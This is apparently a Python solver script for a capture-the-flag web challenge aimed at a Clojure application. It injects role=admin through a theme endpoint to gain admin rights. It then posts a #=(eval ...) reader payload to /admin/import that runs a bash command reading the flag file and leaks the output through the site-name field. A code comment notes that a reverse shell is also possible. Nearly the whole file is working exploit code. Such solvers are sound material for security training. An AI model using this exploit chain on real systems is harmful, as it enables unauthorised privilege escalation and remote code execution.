import sys
import re

import httpx

url = sys.argv[1] if len(sys.argv) == 2 else "http://localhost:5000"

c = httpx.Client(base_url=url)

r = c.post("/theme", params=dict(theme="dark", role="admin"))
r = c.get("/debug/session")
print(r.text)

# we need the (eval ...) form becuase #=() does not support macros
# like 'do' by default. also we could get a revshell here or use
# java.lang.System/getenv if FLAG was leaked there, however the
# :site-name keyword is an excellent exfiltration target.
r = c.post(
    "/admin/import",
    data="""#=(eval
    (do
        (require \'[clojure.java.shell :as sh])
        {:site-name (:out (sh/sh "bash" "-c" "cat /flag-*.txt"))}))
""",
)
print(r.text)

r = c.get("/")
if m := re.search("x3c{.+?}", r.text, re.DOTALL):
    print("flag =", m.group(0))
else:
    print(r.text)
    print("[-] solver failed, are you sure you have the correct target?")
